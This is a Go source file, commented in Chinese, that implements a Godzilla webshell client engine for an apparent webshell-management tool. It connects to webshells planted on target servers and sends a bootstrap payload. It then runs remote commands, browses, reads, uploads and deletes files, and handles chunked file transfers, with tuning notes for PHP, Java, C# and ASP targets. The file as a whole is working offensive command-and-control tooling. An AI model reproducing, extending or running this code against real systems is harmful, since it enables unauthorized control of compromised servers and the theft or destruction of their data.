package godzilla

import (
	"context"
	"fmt"
	"strings"
	"time"

	"xuantong/webshelllistener/engines"
	"xuantong/webshelllistener/engines/godzilla/assets"
	"xuantong/webshelllistener/engines/godzilla/client"
	"xuantong/webshelllistener/engines/godzilla/codec"
	"xuantong/webshelllistener/engines/godzilla/payload"
)

// Engine 是哥斯拉（Godzilla）引擎。
type Engine struct {
	// Timeout 是单次 RPC 的超时。
	Timeout time.Duration
}

// New 创建哥斯拉引擎。
func New() *Engine { return &Engine{Timeout: 20 * time.Second} }

// Name 返回引擎标识。
func (e *Engine) Name() string { return "godzilla" }

// DetectLang 按加密器前缀推断语言（php / java / csharp / asp）。
func DetectLang(codecName string) string {
	u := strings.ToUpper(codecName)
	switch {
	case strings.HasPrefix(u, "JAVA_"):
		return "java"
	case strings.HasPrefix(u, "CSHAP_"):
		return "csharp"
	case strings.HasPrefix(u, "ASP_"):
		return "asp"
	}
	return "php"
}

// LangProfile 返回 语言配置 + 首包 payload + 是否需要请求 gzip。
func LangProfile(lang string) (payload.Profile, []byte, bool) {
	switch lang {
	case "java":
		return payload.JavaProfile, assets.JavaPayload(), true
	case "csharp":
		return payload.CSharpProfile, assets.CSharpPayload(), true
	case "asp":
		return payload.ASPProfile, assets.ASPPayload(), false
	}
	return payload.PHPProfile, assets.PHPPayload(), false
}

// Open 建立到目标 webshell 的会话。
func (e *Engine) Open(ctx context.Context, h *engines.Host) (engines.Session, error) {
	if h.Addr == "" {
		return nil, fmt.Errorf("缺少地址")
	}
	codecName := h.Cred.Codec
	if codecName == "" {
		codecName = "PHP_XOR_BASE64"
	}
	prof, bootPayload, gz := LangProfile(DetectLang(codecName))

	timeout := e.Timeout
	if timeout <= 0 {
		timeout = 20 * time.Second
	}
	cfg := client.Config{
		URL:       h.Addr,
		Pass:      h.Cred.Pass,
		SecretKey: h.Cred.Key,
		Codec:     codecName,
		Encoding:  "UTF-8",
		Timeout:   timeout,
		Gzip:      gz,
	}
	c, err := client.New(cfg)
	if err != nil {
		return nil, err
	}

	if len(bootPayload) > 0 {
		c.SetPayload(bootPayload)
		if err := c.Bootstrap(); err != nil {
			// 投放失败不直接判死：部分马首次请求即失败但后续可恢复
			_ = err
		}
	}

	sh, err := payload.New(c, "UTF-8", prof)
	if err != nil {
		return nil, err
	}

	// 字符集：auto 时探测目标代码页（Windows 中文系统 → GBK）
	encName := strings.TrimSpace(h.Cred.Encoding)
	if encName == "" || strings.EqualFold(encName, "auto") {
		if prof.FixedEncoding != "" {
			if err := sh.SetEncoding(prof.FixedEncoding); err != nil {
				return nil, err
			}
		} else if name, _, derr := sh.DetectEncoding(); derr == nil {
			if err := sh.SetEncoding(name); err != nil {
				return nil, err
			}
		}
	} else if err := sh.SetEncoding(encName); err != nil {
		return nil, err
	}

	if err := ctx.Err(); err != nil {
		return nil, err
	}
	return &session{c: c, sh: sh}, nil
}

// session 是哥斯拉的会话实现。
type session struct {
	c  *client.Client
	sh *payload.Shell
}

func (s *session) Exec(ctx context.Context, cmd string) (string, error) {
	if err := ctx.Err(); err != nil {
		return "", err
	}
	return s.sh.Exec(cmd)
}

func (s *session) Info(ctx context.Context) (map[string]string, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	info, _, err := s.sh.Basics()
	return info, err
}

func (s *session) ListDir(ctx context.Context, path string) ([]engines.Entry, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	rows, err := s.sh.ListDir(path)
	if err != nil {
		return nil, err
	}
	out := make([]engines.Entry, 0, len(rows))
	for _, r := range rows {
		out = append(out, engines.Entry{
			Name:  r.Name,
			IsDir: r.IsDir,
			Size:  r.Size,
			Time:  r.Time,
			Perm:  r.Perm,
		})
	}
	return out, nil
}

func (s *session) ReadFile(ctx context.Context, path string) ([]byte, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	return s.sh.ReadFile(path)
}

func (s *session) WriteFile(ctx context.Context, path string, data []byte) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	return s.sh.UploadFile(path, data)
}

func (s *session) Delete(ctx context.Context, path string) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	return s.sh.DeleteFile(path)
}

func (s *session) Close() error { return s.sh.Close() }

// ---------------------------------------------------------------- 文件操作面

// Mkdir 走哥斯拉原生 newDir（对应 master 的 0xB1）。
func (s *session) Mkdir(ctx context.Context, path string) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	return s.sh.NewDir(path)
}

// Rename 走哥斯拉原生 moveFile（对应 master 的 0xB0）。
func (s *session) Rename(ctx context.Context, from, to string) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	return s.sh.MoveFile(from, to)
}

// ---------------------------------------------------------------- 分片文件面

// FileSize 取远端文件大小（bigFileDownload 的 mode=fileSize）。
func (s *session) FileSize(ctx context.Context, path string) (int64, error) {
	if err := ctx.Err(); err != nil {
		return -1, err
	}
	return s.sh.FileSize(path)
}

// ReadChunk 读一段（bigFileDownload 的 mode=read）。
func (s *session) ReadChunk(ctx context.Context, path string, off int64, n int) ([]byte, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	return s.sh.DownloadChunk(path, off, n)
}

// WriteChunk 从 off 写一段（bigFileUpload）。
func (s *session) WriteChunk(ctx context.Context, path string, off int64, data []byte) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	return s.sh.UploadChunk(path, off, data)
}

// PrepareUpload 让目标文件可追加写。
//
// ASP 的 bigFileUpload 是 LoadFromFile + SaveToFile：目标不存在会直接报
// 「文件无法被打开」，所以要先建空文件；已存在且非空时先删掉，避免旧内容的
// 尾巴留在新文件后面（短内容覆盖长内容）。PHP / Java / C# 是追加写，不需要。
func (s *session) PrepareUpload(ctx context.Context, path string) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	if s.sh.Profile().Name != "asp" {
		return nil
	}
	if n, err := s.sh.FileSize(path); err == nil {
		if n > 0 {
			if err := s.sh.DeleteFile(path); err != nil {
				return fmt.Errorf("清理同名旧文件失败: %w", err)
			}
		} else {
			return nil // 已存在且为空：可以直接追加
		}
	}
	return s.sh.NewFile(path)
}

// ChunkLimit 单次写入上限：IIS 经典 ASP 的 AspMaxRequestEntityAllowed 默认
// 约 200KB，1MB 的片会被 413 拒绝；其余语言用哥斯拉默认的 1MB 更划算。
func (s *session) ChunkLimit() int {
	if s.sh.Profile().Name == "asp" {
		return 128 * 1024
	}
	return 1024 * 1024
}

// Caps 自述能力：哥斯拉引擎的 14 个加密器都支持分片文件面（bigFile*）。
func (e *Engine) Caps() []string { return []string{engines.CapFileStream} }

// Usage 返回 add 指令里哥斯拉的用法。
func (e *Engine) Usage() string {
	return "gsl-host-add <addr> <pass> <key> [codec] [remark]"
}

// ParseArgs 解析哥斯拉的连接参数：
//
//	gsl-host-add <addr> <pass> <key> [codec] [remark]
//
// 哥斯拉的密钥是独立的（不是从口令派生），所以必须显式给；加密器缺省按
// PHP_XOR_BASE64，给了非法名字要在这一步就报错（否则要等到第一次连接）。
func (e *Engine) ParseArgs(args []string) (engines.Credentials, string, error) {
	if len(args) < 3 {
		return engines.Credentials{}, "", fmt.Errorf("用法: %s", e.Usage())
	}
	addr := strings.TrimSpace(args[0])
	pass := args[1]
	key := args[2]
	if addr == "" {
		return engines.Credentials{}, "", fmt.Errorf("缺少马地址")
	}
	if pass == "" || key == "" {
		return engines.Credentials{}, "", fmt.Errorf("哥斯拉必须同时给出口令和密钥（%s）", e.Usage())
	}
	cred := engines.Credentials{Pass: pass, Key: key, Codec: "PHP_XOR_BASE64"}
	if len(args) >= 4 && strings.TrimSpace(args[3]) != "" && args[3] != "-" {
		name := strings.ToUpper(strings.TrimSpace(args[3]))
		if _, err := codec.New(name, pass, key); err != nil {
			return engines.Credentials{}, "", fmt.Errorf("未知的哥斯拉加密器 %q（可用: %s）", args[3], strings.Join(codec.Names(), ", "))
		}
		cred.Codec = name
	}
	remark := ""
	if len(args) >= 5 {
		remark = strings.Join(args[4:], " ")
	}
	return cred, remark, nil
}

func init() { engines.Register(New()) }
